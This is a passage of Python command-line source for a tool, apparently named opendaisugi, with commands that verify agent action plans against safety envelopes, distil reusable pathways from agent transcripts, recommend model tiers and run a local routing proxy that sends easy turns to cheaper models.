    json_output: bool = typer.Option(False, "--json", help="Emit VerificationResult as JSON."),
) -> None:
    """Verify an action plan against a safety envelope."""
    from opendaisugi.verify import verify

    # plan_path/envelope_path are `typer.Argument(exists=True)`/`typer.Option(exists=True)`,
    # so Typer rejects a missing file before this body runs — only a parse failure
    # on an existing file is reachable here.
    try:
        plan = ActionPlan(**yaml.safe_load(plan_path.read_text()))
    except (yaml.YAMLError, ValueError) as e:
        _fail(
            f"Tried to verify the plan {plan_path}.",
            f"It did not parse: {str(e).splitlines()[0]}",
            "Fix the file and run again.",
            code=2,
        )
    try:
        envelope = Envelope(**yaml.safe_load(envelope_path.read_text()))
    except (yaml.YAMLError, ValueError) as e:
        _fail(
            f"Tried to verify against the envelope {envelope_path}.",
            f"It did not parse: {str(e).splitlines()[0]}",
            "Fix the file and run again.",
            code=2,
        )

    result = verify(plan, envelope)

    if json_output:
        typer.echo(json.dumps(result.model_dump(mode="json"), indent=2))
    else:
        status = "OK" if result.ok else "FAILED"
        typer.echo(f"Verification: {status}")
        typer.echo(f"  plan:     {result.plan_id}")
        typer.echo(f"  envelope: {result.envelope_id}")
        typer.echo(f"  duration: {result.duration_ms:.2f}ms")
        if result.violations:
            typer.echo("  violations:")
            for v in result.violations:
                typer.echo(f"    - [{v.stage}] {v.message}")
        if result.warnings:
            typer.echo("  warnings:")
            for w in result.warnings:
                typer.echo(f"    - {w}")

    raise typer.Exit(code=0 if result.ok else 1)


@app.command("tend", hidden=True)
def tend_cmd(
    data_dir: Path = typer.Option(
        data_home(),
        "--data-dir",
        help="Daisugi data directory.",
    ),
    model: str = typer.Option(
        "anthropic/claude-sonnet-4-20250514",
        "--model",
        help="Model used for template generalization + improvement.",
    ),
    min_traces: int = typer.Option(3, "--min-traces", help="Minimum cluster size to distill."),
    lookback_days: int = typer.Option(
        30, "--lookback-days", help="How far back to scan the journal."
    ),
    dry_run: bool = typer.Option(
        False, "--dry-run", help="Run the pipeline but do not store pathways."
    ),
    explain_clusters: bool = typer.Option(
        False,
        "--explain-clusters",
        help="Dry run: print each cluster's size, projects and cosine ranges; write nothing.",
    ),
    compare_matchers: bool = typer.Option(
        False,
        "--compare-matchers",
        help="With --explain-clusters: cluster again with each local meaning-based matcher; "
        "no download.",
    ),
    json_output: bool = typer.Option(
        False, "--json", help="With --explain-clusters: machine-readable JSON output."
    ),
) -> None:
    """Run the distiller. Scans successful traces and produces compiled pathways."""
    import asyncio

    if explain_clusters or compare_matchers:
        _explain_clusters(data_dir, model, min_traces, lookback_days, json_output, compare_matchers)
        return

    from opendaisugi import Daisugi, console
    from opendaisugi.local_setup import load_configured_tier1

    tier1 = load_configured_tier1(data_dir)  # defer distillation LLM calls to a wired local model

    # Dry-run uses an in-memory SQLite so no bytes land in the user's data
    # dir; the pathway rows are discarded at process exit.
    if dry_run:
        from opendaisugi.pathway_store import PathwayStore

        dry_store = PathwayStore(":memory:")
        d = Daisugi(data_dir=data_dir, model=model, pathway_store=dry_store, tier1=tier1)
    else:
        d = Daisugi(data_dir=data_dir, model=model, pathway_store=True, tier1=tier1)

    with console.step("tending the garden"):
        report = asyncio.run(d.tend(min_traces=min_traces, lookback_days=lookback_days))
    typer.echo(
        f"tend complete: created={report.created} updated={report.updated} "
        f"skipped={report.skipped} in {report.duration_s:.1f}s"
    )
    if report.pathways:
        typer.echo(f"  {len(report.pathways)} pathway(s): {', '.join(report.pathways)}")
    for w in report.warnings:
        typer.echo(f"  warning: {w}")


class _NoJournal:
    """The journal of a data directory that has none: no traces. Opening a
    Journal would make one, and the explain pass writes nothing."""

    def __init__(self, data_dir: Path) -> None:
        self.data_dir = data_dir

    def list_successful_traces(self, *, since: float | None = None) -> list:
        return []


def _explain_clusters(
    data_dir: Path,
    model: str,
    min_traces: int,
    lookback_days: int,
    json_output: bool,
    compare: bool = False,
) -> None:
    """`tend --explain-clusters`: the clusters tend would form, as numbers and
    project folder names only. No model is called and nothing is written.
    --compare-matchers (which implies it) clusters the same traces again with
    today's matcher and each meaning-based one that runs here with no
    download."""
    from opendaisugi._search import COMPARE_MATCHERS, effective_matcher
    from opendaisugi.distiller import Distiller
    from opendaisugi.journal import Journal
    from opendaisugi.pathway_store import PathwayStore

    if (data_dir / "journal" / "index.db").exists():
        journal = Journal(data_dir=data_dir)
    else:
        journal = _NoJournal(data_dir)
    d = Distiller(
        journal=journal,  # type: ignore[arg-type]
        pathway_store=PathwayStore(":memory:"),
        model=model,
        min_traces=min_traces,
        lookback_days=lookback_days,
    )
    exp = d.explain_clusters()
    if compare and exp.totals is not None:
        keys = list(dict.fromkeys([effective_matcher(), *COMPARE_MATCHERS]))
        exp.matchers = d.compare_matchers(keys)
    if json_output:
        typer.echo(json.dumps(exp.model_dump(mode="json"), indent=2))
        return
    for i, c in enumerate(exp.clusters, 1):
        projects = ",".join(p if p is not None else "(no project)" for p in c.projects)
        line = (
            f"cluster {i}: projects={projects} size={c.size} task min={c.task.min:.3f} "
            f"median={c.task.median:.3f} max={c.task.max:.3f}"
        )
        if c.shape is None:
            line += " shape -"
        else:
            line += (
                f" shape min={c.shape.min:.3f} median={c.shape.median:.3f} max={c.shape.max:.3f}"
            )
        kept = "-" if c.permissions.kept is None else str(c.permissions.kept)
        lifted = "-" if c.permissions.with_lifting is None else str(c.permissions.with_lifting)
        line += f" permissions kept={kept} lifted={lifted}"
        typer.echo(line)
    if exp.totals is not None:
        t = exp.totals
        typer.echo(
            f"total: {t.clusters} cluster(s), {t.traces} trace(s), {t.projects} project(s), "
            f"{t.distillable} at or above min_traces={t.min_traces}"
        )
    for m in exp.matchers or []:
        name = f"{m.matcher} (today)" if m.today else m.matcher
        if not m.available:
            typer.echo(f"matcher {name}: not available: {m.reason}")
            continue

        def _num(x: float | None) -> str:
            return "-" if x is None else f"{x:.3f}"

        sizes = ",".join(str(n) for n in m.sizes or []) or "-"
        typer.echo(
            f"matcher {name}: threshold={m.threshold:.2f} clusters={m.clusters} sizes={sizes} "
            f"task median={_num(m.task_median)} shape median={_num(m.shape_median)} "
            f"{m.distillable} at or above min_traces={min_traces}"
        )
    for w in exp.warnings:
        typer.echo(f"  warning: {w}")


@app.command("onboard", hidden=True)
def onboard_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    model: str = typer.Option(
        "anthropic/claude-sonnet-4-20250514",
        "--model",
        help="Model for episode splitting + distillation (envelopes are inferred, no LLM).",
    ),
    llm: str | None = typer.Option(
        None,
        "--llm",
        help="LLM backend: api | claude-code. Default: auto-detect.",
    ),
    limit: int = typer.Option(None, "--limit", help="Process only the N most recent transcripts."),
    harness: list[str] = typer.Option(
        None,
        "--harness",
        help="Only process these harnesses (repeatable). Default: all discovered.",
    ),
    min_tools: int = typer.Option(
        3, "--min-tools", help="Merge episodes below this tool-call count."
    ),
    max_tools: int = typer.Option(
        30, "--max-tools", help="LLM-split episodes above this tool-call count."
    ),
    min_traces: int = typer.Option(
        3, "--min-traces", help="Minimum cluster size to distill a pathway."
    ),
    lookback_days: int = typer.Option(
        3650,
        "--lookback-days",
        help="How far back to scan ingested traces when distilling (default: all history).",
    ),
    threshold: float | None = typer.Option(
        None,
        "--threshold",
        help="Pathway clustering/retrieval similarity threshold (0-1); "
        "default: the active backend's (0.55 MiniLM / 0.59 potion / 0.25 lexical).",
    ),
    dry_run: bool = typer.Option(
        False,
        "--dry-run",
        help="Preview: discover and deterministically verify each episode "
        "(reports would-be pass/fail); makes NO model calls and writes no traces "
        "or pathways. Episodes large enough to need the LLM splitter are skipped.",
    ),
    allow_no_embedder: bool = typer.Option(
        False,
        "--allow-no-embedder",
        help="Onboard without the pathway embedder: builds the verified journal "
        "but distils NO token-saving pathways.",
    ),
    allow_shell_decomposition: bool | None = _DECOMPOSE_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Turn existing conversations into token-saving pathways — the day-one flow.

    Discovers your existing agent transcripts (Claude Code, Codex, ...), replays
    them into the verified journal, and distills reusable pathways so that from
    today matching tasks skip envelope generation (token savings) and every
    replayed action is verified (trust).
    """
    _check_llm_flag(llm)
    if llm is not None:
        os.environ["OPENDAISUGI_LLM_BACKEND"] = llm
    _echo_resolved(data_dir)

    # Pathway clustering IS the token-saving payoff, and it needs the embedder.
    # Without it a real onboard would spend model tokens on envelope generation
    # and distil zero pathways — so refuse up front (fail before spending), with
    # an explicit opt-out for the "I only want the verified journal" case. A
    # dry-run makes no calls, so it proceeds but says the payoff will be missing.
    # The check reads the matcher in effect, after the package-absence fallback
    # to lexical (ADR-0019), as `status` does: only a matcher that is not built
    # at all turns pathways off.
    from opendaisugi._search import active_model_name, selected_matcher
    from opendaisugi.exceptions import MatcherNotAvailable

    try:
        active_model_name()
    except MatcherNotAvailable:
        key = selected_matcher()
        msg_fix = "  Set matcher_model: lexical or potion in config.yaml"
        if dry_run:
            typer.echo(
                f"note: matcher_model {key!r} is not a built embedder, so a real onboard "
                "would distil NO token-saving pathways.\n" + msg_fix,
                err=True,
            )
        elif not allow_no_embedder:
            typer.echo(
                "onboard needs the pathway embedder to turn traces into token-saving "
                f"pathways, but matcher_model {key!r} is not a built embedder. Without it "
                "this run would spend model tokens on envelope generation and distil ZERO "
                "pathways.\n" + msg_fix + "\n"
                "  Or build only the verified journal (no pathways):  --allow-no-embedder",
                err=True,
            )
            raise typer.Exit(code=2)

    from opendaisugi import console
    from opendaisugi.ingest import ingest_episodes
    from opendaisugi.local_setup import load_configured_tier1
    from opendaisugi.onboarding import DiscoveredTranscript, onboard

    decompose = _resolve_decompose(allow_shell_decomposition, data_dir / "config.yaml")
    from opendaisugi.journal import Journal

    journal = Journal(data_dir=data_dir)
    tier1 = load_configured_tier1(
        data_dir
    )  # defer distillation LLM calls to a qualified local model if wired

    # Content-addressed cache of LLM episode-split boundaries, so re-onboarding
    # the same transcripts doesn't re-pay the splitter. Skipped in dry-run: no
    # splitting happens there, and a dry run must not write to the data dir.
    from opendaisugi.parsers.claude_code import SPLIT_PROMPT_VERSION
    from opendaisugi.split_cache import SplitCache

    split_cache = (
        None
        if dry_run
        else SplitCache(data_dir / "split_cache.db", prompt_version=SPLIT_PROMPT_VERSION)
    )

    def parse_one(t: "DiscoveredTranscript"):
        # The harness id doubles as the parser format name (claude-code, ...).
        # A --dry-run must make ZERO model calls (it is "discover + report only").
        # The parser's LLM episode-splitter fires for any episode over max_tools
        # and runs before the dry-run check, so lift the cap above any real episode
        # in dry-run to disable it — otherwise a "free" preview silently bills the
        # user for `claude -p` splitting calls across every large transcript.
        effective_max_tools = 10**9 if dry_run else max_tools
        if t.harness not in _ONBOARD_HARNESSES:
            # pi and OpenCode parse through `journal parse --format`; onboard does
            # not discover their session trees yet.
            return None
        try:
            parser = get_parser(
                t.harness,
                min_tools=min_tools,
                max_tools=effective_max_tools,
                model=model,
                split_cache=split_cache,
            )
        except ValueError:
            return None  # no parser registered for this harness — onboard skips + warns
        return parser.parse(t.path)

    async def ingest_one(parse_result):
        return await ingest_episodes(
            parse_result,
            journal,
            dry_run=dry_run,
            allow_shell_decomposition=decompose,
            # A dry-run can't LLM-split, so preview only episodes the real run
            # wouldn't split either (<= max_tools); larger ones are skipped, not
            # verified whole (which would give a misleading coarse verdict).
            preview_max_steps=max_tools if dry_run else None,
        )

    async def run_tend():
        from opendaisugi import Daisugi

        d = Daisugi(
            data_dir=data_dir,
            model=model,
            pathway_store=True,
            pathway_threshold=threshold,
            tier1=tier1,
        )
        return await d.tend(
            min_traces=min_traces,
            lookback_days=lookback_days,
            similarity_threshold=threshold,
        )

    report = asyncio.run(
        onboard(
            parse_one=parse_one,
            ingest_one=ingest_one,
            run_tend=run_tend,
            harnesses=list(harness) if harness else None,
            limit=limit,
            dry_run=dry_run,
            # stderr, not stdout: progress is not a result (clig.dev), and
            # console.note() is silenced under -q — typer.echo(..., err=False)
            # was neither.
            progress=None if json_output else console.note,
        )
    )

    if decompose:
        from opendaisugi.shell_decompose import parser_available

        if not parser_available():
            report.warnings.append(
                "shell decomposition is ON but the bash grammar isn't installed — every "
                "compound command was DENIED (fail-closed). Install it with: "
                "uv add 'opendaisugi[shell]'"
            )

    if json_output:
        typer.echo(json.dumps(report.__dict__, indent=2, default=str))
        return

    typer.echo("")
    by = ", ".join(f"{k}: {v}" for k, v in sorted(report.by_harness.items())) or "—"
    typer.echo(
        f"Discovered {report.transcripts_found} transcript(s); "
        f"processed {report.transcripts_processed} ({by})."
    )
    if dry_run:
        previewed = report.traces_passed + report.traces_failed
        typer.echo("Preview — deterministic verify, no model calls, nothing written:")
        typer.echo(
            f"  {previewed} episode(s) previewed: {report.traces_passed} would verify, "
            f"{report.traces_failed} would fail"
            + (f"; {report.traces_skipped} already present" if report.traces_skipped else "")
        )
        if report.traces_preview_skipped:
            # These are excluded from the pass/fail above, so that pair is a
            # verdict on a SUBSET, not the whole corpus — say so plainly.
            typer.echo(
                f"  {report.traces_preview_skipped} more episode(s) too large to preview here — a "
                f"real onboard LLM-splits each into sub-episodes (which mostly verify), so the "
                f"counts above cover only the {previewed} that don't need splitting."
            )
        if not decompose and report.traces_failed:
            typer.echo(
                "  tip: many failures are compound shells (a && b) rejected without "
                "decomposition — add --allow-shell-decomposition to preview them as they'd run."
            )
        typer.echo("Dry run — re-run without --dry-run to journal + distill.")
    else:
        typer.echo(
            f"Journal: {report.traces_passed} verified, {report.traces_failed} failed, "
            f"{report.traces_skipped} already present."
        )
        typer.echo(f"Pathways: {report.pathways_created} new, {report.pathways_updated} updated.")
        if report.pathways_created or report.pathways_updated:
            typer.echo(
                "  → Token routing is live: matching tasks now skip envelope generation (Tier-0)."
            )
        typer.echo(
            f"  → Trust: replay any action with `daisugi journal replay <id>`; "
            f"journal at {data_dir / 'journal'}."
        )
    for w in report.warnings:
        typer.echo(f"  warning: {w}")


@app.command("route", hidden=True)
def route_cmd(
    task: str = typer.Argument(..., help="The task to get a routing recommendation for."),
    rest: list[str] = typer.Argument(
        None, help="With the word feedback as the task: a turn id, then good or bad."
    ),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory (pathway store)."
    ),
    cheap_model: str = typer.Option(
        "claude-haiku-5-5", "--cheap-model", help="Model recommended for easy tasks."
    ),
    frontier_model: str = typer.Option(
        "claude-opus-5", "--frontier-model", help="Model recommended for hard tasks."
    ),
    threshold: float | None = typer.Option(
        None, "--threshold", help="Pathway-match threshold (0-1); default: active backend's."
    ),
    harness: str = typer.Option(
        "claude-code",
        "--harness",
        help="Host harness: claude-code, codex, ollama/local, hermes, openclaw. "
        "The Anthropic advisor-tool pairing is only suggested on Claude/Anthropic harnesses.",
    ),
    knn: bool = typer.Option(
        False,
        "--knn",
        help="Also show the knn router's choice and its nearest past turns "
        "(reads <data-dir>/router/routing.db).",
    ),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Recommend the cheapest viable model/tier for a task.

    A repeat task that matches a distilled pathway routes to Tier-0 (reuse —
    near-free and re-verified); an easy novel task to a cheap model; a hard novel
    task to the frontier (or, on a Claude/Anthropic harness, the advisor-tool pairing).

    `daisugi route feedback <turn-id> good|bad` sets by hand the outcome of a turn the
    knn router booked. Turn ids show in `daisugi router status`.
    """
    from opendaisugi.pathway_store import PathwayStore
    from opendaisugi.routing import RouteAdvisor, advisor_tool_available_for_harness

    if task == "feedback":
        _route_feedback(data_dir, rest or [], json_output)
        return
    if rest:
        raise typer.BadParameter(f"unexpected extra argument {rest[0]!r}")

    db = data_dir / "pathways.db"
    store = PathwayStore(db) if db.exists() else None
    advisor = RouteAdvisor(
        pathway_store=store,
        cheap_model=cheap_model,
        frontier_model=frontier_model,
        threshold=threshold,
        advisor_tool_available=advisor_tool_available_for_harness(harness),
    )
    advice = advisor.advise(task)
    view = None
    if knn:
        from opendaisugi.route_knn import knn_view

        view = knn_view(task, data_dir, requested=frontier_model, cheap_model=cheap_model)

    if json_output:
        out = dict(advice.__dict__)
        if view is not None:
            out["knn"] = view
        typer.echo(json.dumps(out, indent=2))
        return

    typer.echo(f"route: {advice.tier}" + (f"  →  {advice.model}" if advice.model else ""))
    typer.echo(f"  difficulty: {advice.difficulty:.2f}")
    if advice.pathway_id:
        typer.echo(f"  pathway:    {advice.pathway_id}")
    typer.echo(f"  why:        {advice.reason}")
    if view is not None:
        from opendaisugi.route_knn import knn_view_lines

        for line in knn_view_lines(view):
            typer.echo(line)


def _route_feedback(data_dir: Path, rest: list[str], json_output: bool) -> None:
    """`daisugi route feedback <turn-id> good|bad`: set one booked turn's outcome."""
    from opendaisugi.route_knn import BAD, GOOD, OutcomeStore

    if len(rest) != 2:
        raise typer.BadParameter("usage: daisugi route feedback <turn-id> good|bad")
    turn_id, outcome = rest
    if outcome not in (GOOD, BAD):
        raise typer.BadParameter(f"the outcome must be good or bad, not {outcome!r}")
    store = OutcomeStore(data_dir / "router" / "routing.db")
    if not store.set_outcome(turn_id, outcome):
        _fail(
            f"no booked turn {turn_id!r}.",
            "the knn router books turns in <data-dir>/router/routing.db.",
            "see the turn ids with: daisugi router status",
            code=1,
        )
    if json_output:
        typer.echo(json.dumps({"turn_id": turn_id, "outcome": outcome}))
    else:
        typer.echo(f"turn {turn_id}: outcome set to {outcome}")


@router_app.command("serve")
def router_cmd(
    host: str = typer.Option("127.0.0.1", "--host", help="Bind address."),
    port: int = typer.Option(8787, "--port", help="Bind port."),
    upstream: str = typer.Option(
        "https://api.anthropic.com",
        "--upstream",
        help="Where saved turns go: a raw provider (replace) or a NeMo Switchyard endpoint "
        "(compose — it does trained routing, we add reuse + the journal on top).",
    ),
    cheap_model: str = typer.Option(
        "claude-haiku-5-5", "--cheap-model", help="Model an easy turn is routed onto."
    ),
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory (holds the turn journal)."
    ),
    capture_answers: bool = typer.Option(
        False,
        "--capture-answers/--no-capture-answers",
        help="Persist each turn's raw response text to <data-dir>/router/answers.jsonl (a "
        "bounded ring) for freshness-checked reuse. Opt-in and off by default — this is the "
        "one place the router retains response content, so leave it off unless you want "
        "that reuse.",
    ),
    local_model: str = typer.Option(
        None,
        "--local-model",
        help="A qualified local model id (ADR-0015): easy turns take this rung ahead of "
        "any cloud downgrade — zero quota, and cache stickiness never blocks it. "
        "Defaults to router_local_model from config.yaml.",
    ),
    openai_upstream: str = typer.Option(
        "https://api.openai.com",
        "--openai-upstream",
        help="Upstream for OpenAI-wire requests (…/chat/completions — Codex and every "
        "OpenAI-wire agent).",
    ),
    openai_cheap_model: str = typer.Option(
        "gpt-5-mini",
        "--openai-cheap-model",
        help="Model an easy OpenAI-wire turn is routed onto (must be a model the OpenAI "
        "upstream serves). Empty string disables routing on that wire (pure passthrough).",
    ),
    upstream_kind: str = typer.Option(
        None,
        "--upstream-kind",
        help="The host --upstream names: anthropic for the real API, or ollama or "
        "anthropic-compatible for a self-hosted host. The router always sends --upstream "
        "Anthropic Messages (/v1/messages); an OpenAI-only host goes on --openai-upstream. "
        "Defaults to "
        "the kind `daisugi tiers setup --remote` recorded for the host, but only when "
        "--upstream still points at that same recorded host. Any other --upstream, the default real "
        "Anthropic API included, defaults to anthropic. A non-anthropic kind makes the "
        "router answer Claude Code's count_tokens preflight itself instead of forwarding "
        "it. Most self-hosted servers do not implement that route.",
    ),
    routing_mode: str = typer.Option(
        None,
        "--routing-mode",
        help="Who picks the model for each turn: rules, the built-in heuristic; "
        "switchyard, NVIDIA NeMo Switchyard started as a managed child on loopback, which "
        "replaces --upstream; knn, which learns from the outcomes of similar past turns; "
        "model, where routing_model picks from the allowed names; "
        "or off, which forwards each turn unchanged and only meters "
        "it. Defaults to routing_mode in config.yaml.",
    ),
    switchyard_config: Path = typer.Option(
        None,
        "--switchyard-config",
        help="Your own Switchyard TOML file. The router leaves it as it is and reads the "
        "two tiers of the route switchyard_route_id from it. Without it, the router "
        "writes <data-dir>/switchyard.toml from config.yaml on each start.",
    ),
    switchyard_port: int = typer.Option(
        4000, "--switchyard-port", help="The loopback port of the managed switchyard-server."
    ),
) -> None:
    """Run the token-saving router: a local proxy any harness points at via base_url.

    It forwards each whole agent turn to the provider, first routing an easy turn onto the
    cheap model (never overriding a hard turn) and journalling what that saved. It fails open
    — if it can't route or the cheap model rejects a turn, the original goes through untouched,
    so you lose savings, never the turn. Point a harness at it, e.g.::

        ANTHROPIC_BASE_URL=http://127.0.0.1:8787 claude

    The same proxy speaks the OpenAI wire on …/chat/completions, so Codex points at it too
    (config.toml model_providers base_url = "http://127.0.0.1:8787/v1", wire_api = "chat").

    The Anthropic wire follows config.yaml while it runs: a change to the file, a SIGHUP,
    or a loopback POST /_reload rebuilds the router for the next turn. A --local-model flag
    outranks the file for the life of the process. The OpenAI wire does not reload; its
    cheap model is the --openai-cheap-model flag.

    With --routing-mode switchyard the router starts switchyard-server on loopback,
    sends each Anthropic-wire turn to its route, and journals the target that
    served it. It stops the child when it exits. The routing mode is read
    once at start; a change to routing_mode needs a restart.
    """
    from opendaisugi.config import load_config
    from opendaisugi.model_host import (
        OPENAI_HOST_FIX,
        OPENAI_HOST_WHY,
        UPSTREAM_KINDS,
        upstream_kind_for_recorded_host,
    )

    try:
        from opendaisugi.router_asgi import serve_router
    except ImportError as e:
        typer.echo(_EXTRA_MISSING.format(extra="router", what="The router"), err=True)
        raise typer.Exit(1) from e

    if routing_mode is None:
        routing_mode = load_config(data_dir / "config.yaml").routing_mode
    if routing_mode not in _ROUTING_MODES:
        _fail(
            f"unknown --routing-mode {routing_mode!r}.",
            "the router knows five choosers.",
            f"choose one of: {', '.join(_ROUTING_MODES)}",
            code=1,
        )

    # The flag stays None here so the file rung stays live: serve_router
    # re-reads router_local_model on every config change, and a flag given
    # here outranks the file for the life of the process.
    cfg_models = load_config(data_dir / "config.yaml")
    shown_local_model = local_model or cfg_models.router_local_model
    if upstream_kind == "openai-compatible":
        _fail(
            "--upstream-kind 'openai-compatible' is not a wire the router speaks.",
            OPENAI_HOST_WHY,
            OPENAI_HOST_FIX,
            code=1,
        )
    if upstream_kind is not None and upstream_kind not in UPSTREAM_KINDS:
        _fail(
            f"unknown --upstream-kind {upstream_kind!r}.",
            "the router only knows the wires it can shim count_tokens for.",
            f"choose one of: {', '.join(UPSTREAM_KINDS)}",
            code=1,
        )
    if upstream_kind is None:
        # Trust the recorded kind only when --upstream names that same host.
        # A stale recording plus the default, the real Anthropic API, must
        # never make this router shim a real, working count_tokens call.
        # A recorded host is self-hosted whatever wire it speaks, so its
        # kind maps onto the shim's vocabulary and never onto "anthropic".
        cfg = load_config()
        recorded = (
            cfg.llm_base_url
            and cfg.llm_host_kind
            and upstream.rstrip("/") == cfg.llm_base_url.rstrip("/")
        )
        upstream_kind = (
            upstream_kind_for_recorded_host(cfg.llm_host_kind) if recorded else "anthropic"
        )
        if upstream_kind is None and routing_mode != "switchyard":
            _fail(
                f"the recorded host {upstream} speaks the OpenAI wire.",
                OPENAI_HOST_WHY,
                OPENAI_HOST_FIX,
                code=1,
            )
    pipeline_mode = {
        "rules": "rules",
        "switchyard": "external",
        "knn": "knn",
        "model": "model",
        "off": "off",
    }[routing_mode]
    external = None
    switchyard_child = None
    if routing_mode == "switchyard":
        external, upstream, switchyard_child = _start_switchyard_for_router(
            data_dir, switchyard_config, switchyard_port
        )
        # Switchyard serves /v1/messages/count_tokens through the route, so
        # the router forwards it instead of answering it.
        upstream_kind = "anthropic"
    typer.echo(f"opendaisugi router  →  {upstream}")
    typer.echo(f"  routing mode: {routing_mode}")
    if shown_local_model and routing_mode == "rules":
        typer.echo(f"  local rung: easy turns go to {shown_local_model}")
    if routing_mode == "knn":
        typer.echo(f"  knn outcomes: {data_dir}/router/routing.db")
    if routing_mode == "model":
        typer.echo(f"  routing model: {cfg_models.routing_model or 'not set'}")
        typer.echo(f"  outcomes: {data_dir}/router/routing.db")
    if cfg_models.router_grader not in (None, "", "off"):
        typer.echo(f"  grader: {cfg_models.router_grader}")
    typer.echo(f"  listening on http://{host}:{port}  (journal: {data_dir}/router/turns.jsonl)")
    typer.echo(
        f"  config reload: on change to {data_dir}/config.yaml, on SIGHUP, "
        f"or POST http://{host}:{port}/_reload from this machine"
    )
    typer.echo(f"  point your harness at it:  ANTHROPIC_BASE_URL=http://{host}:{port}")
    if openai_cheap_model:
        typer.echo(
            f"  OpenAI wire: …/chat/completions → {openai_upstream} "
            f"(easy turns → {openai_cheap_model})"
        )
    if capture_answers:
        typer.echo(f"  capturing answers to:      {data_dir}/router/answers.jsonl")
    stop_child = _switchyard_cleanup(switchyard_child)
    try:
        serve_router(
            host=host,
            port=port,
            upstream_base_url=upstream,
            upstream_kind=upstream_kind,
            data_dir=data_dir,
            local_model=local_model,
            cheap_model=cheap_model,
            capture_answers=capture_answers,
            openai_upstream_base_url=openai_upstream,
            openai_cheap_model=openai_cheap_model or None,
            routing_mode=pipeline_mode,
            external=external,
        )
    finally:
        stop_child()


def _switchyard_cleanup(switchyard_child):
    """The router's exit cleanup for its Switchyard child: stop the child
    and remove its state file, once. It runs on a normal exit, and from a
    SIGTERM handler that then ends the process by SIGTERM as before.
    uvicorn keeps SIGTERM while it serves, drains, puts this handler back
    and raises the signal again, so the cleanup runs after the drain. The
    cleanup puts back the SIGTERM handler that was there before."""
    import contextlib
    import signal

    done = []
    previous = []

    def stop_child() -> None:
        if switchyard_child is None or done:
            return
        done.append(True)
        if previous and previous[0] is not None:
            with contextlib.suppress(ValueError):
                signal.signal(signal.SIGTERM, previous[0])
        from opendaisugi.routing_switchyard import stop_own_child

        handle, state_path = switchyard_child
        typer.echo(f"  switchyard: {stop_own_child(handle, state_path, wait_s=5.0)}")

    def on_sigterm(signum, frame):  # noqa: ARG001 - signal handler signature
        stop_child()
        signal.signal(signal.SIGTERM, signal.SIG_DFL)
        os.kill(os.getpid(), signal.SIGTERM)

    if switchyard_child is not None:
        with contextlib.suppress(ValueError):
            # Not on the main thread: the exit cleanup still runs.
            previous.append(signal.signal(signal.SIGTERM, on_sigterm))
    return stop_child


_ROUTING_MODES = ("rules", "switchyard", "knn", "model", "off")


def _start_switchyard_for_router(data_dir: Path, own_config: Path | None, port: int):
    """Start the managed child for `daisugi router serve --routing-mode switchyard`.

    Returns (ExternalRouterConfig, upstream URL, (handle, state file path)). Every
    failure exits: a missing binary or a child that will not answer with 3,
    a config it cannot meter with 1. The router never runs in switchyard
    mode without a healthy child and a target pair to meter by.
    """
    from opendaisugi.config import load_config
    from opendaisugi.router_pipeline import ExternalRouterConfig
    from opendaisugi.routing_switchyard import (
        SwitchyardConfigError,
        check_prerequisite,
        child_files_for,
        client_auth_from_toml,
        client_auth_modes,
        locate_binary,
        render_switchyard_toml,
        route_targets_from_toml,
        start_switchyard,
        state_path_for,
        targets_from_config,
        write_switchyard_config,
    )

    problem = check_prerequisite()
    if problem:
        typer.echo(problem, err=True)
        raise typer.Exit(code=3)
    cfg = load_config(data_dir / "config.yaml")
    prices: dict[str, tuple[float, float]] = {}
    # The child loads its own per-port copy, so a later install or another
    # router cannot change what it runs or who it bills.
    files = child_files_for(data_dir, port)
    copy_name = files["config"].name
    if own_config is not None:
        try:
            own_text = Path(own_config).read_text(encoding="utf-8")
        except (OSError, UnicodeDecodeError) as exc:
            _fail(
                f"cannot read {own_config}: {exc}",
                "the router copies your Switchyard config before it starts the child.",
                "check the path you gave to --switchyard-config.",
                code=1,
            )
        config_path = write_switchyard_config(files["config"].parent, own_text, name=copy_name)
        auth = None
    else:
        targets = targets_from_config(cfg)
        if targets is None:
            _fail(
                "no efficient model is set for Switchyard.",
                "the stage router needs a cheaper tier to choose.",
                "run: daisugi install --router --routing-mode switchyard --efficient-model <id>",
                code=1,
            )
        try:
            text = render_switchyard_toml(targets, route_id=cfg.switchyard_route_id)
        except ValueError as exc:
            _fail(
                f"cannot write the Switchyard config: {exc}",
                "the values in config.yaml do not make a valid route.",
                "fix switchyard_* in config.yaml, or run daisugi install again.",
                code=1,
            )
        config_path = write_switchyard_config(files["config"].parent, text, name=copy_name)
        auth = client_auth_modes(targets)
        if targets.efficient_local:
            # A local model spends no provider quota and no dollars.
            prices[targets.efficient_id] = (0.0, 0.0)
    try:
        capable, efficient = route_targets_from_toml(config_path, cfg.switchyard_route_id)
    except SwitchyardConfigError as exc:
        _fail(
            f"cannot meter this Switchyard config: {exc}",
            "the router books each turn by the two tiers of the route it sends.",
            "name a stage_router route with id switchyard_route_id, or pass a "
            "--switchyard-config that has one.",
            code=1,
        )
    if auth is None:
        auth = client_auth_from_toml(config_path, cfg.switchyard_route_id)
    state_path = state_path_for(data_dir, port)
    handle, msg = start_switchyard(
        config_path,
        port=port,
        binary=locate_binary(),
        routing_log_path=files["routing_log"],
        log_path=files["log"],
        state_path=state_path,
        route_id=cfg.switchyard_route_id,
        auth=auth,
    )
    typer.echo(f"  switchyard: {msg}")
    if handle is None:
        raise typer.Exit(code=3)
    typer.echo(f"  switchyard config: {config_path}")
    typer.echo(f"  capable tier: {capable}   efficient tier: {efficient}")
    if auth is not None:
        typer.echo(f"  capable auth: {auth['capable']}")
        typer.echo(f"  efficient auth: {auth['efficient']}")
    external = ExternalRouterConfig(
        route_id=cfg.switchyard_route_id,
        capable_target=capable,
        efficient_target=efficient,
        prices=prices,
    )
    return external, handle.base_url, (handle, state_path)


@app.command("distill-repeats", hidden=True)
def distill_repeats_cmd(
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR,
        "--data-dir",
        help="Daisugi data directory (reads <data-dir>/router/turns.jsonl).",
    ),
    top: int = typer.Option(20, "--top", help="Maximum number of rows to print."),
) -> None:
    """Rank repeated router asks into a reuse worklist — the frontier spend, ranked.

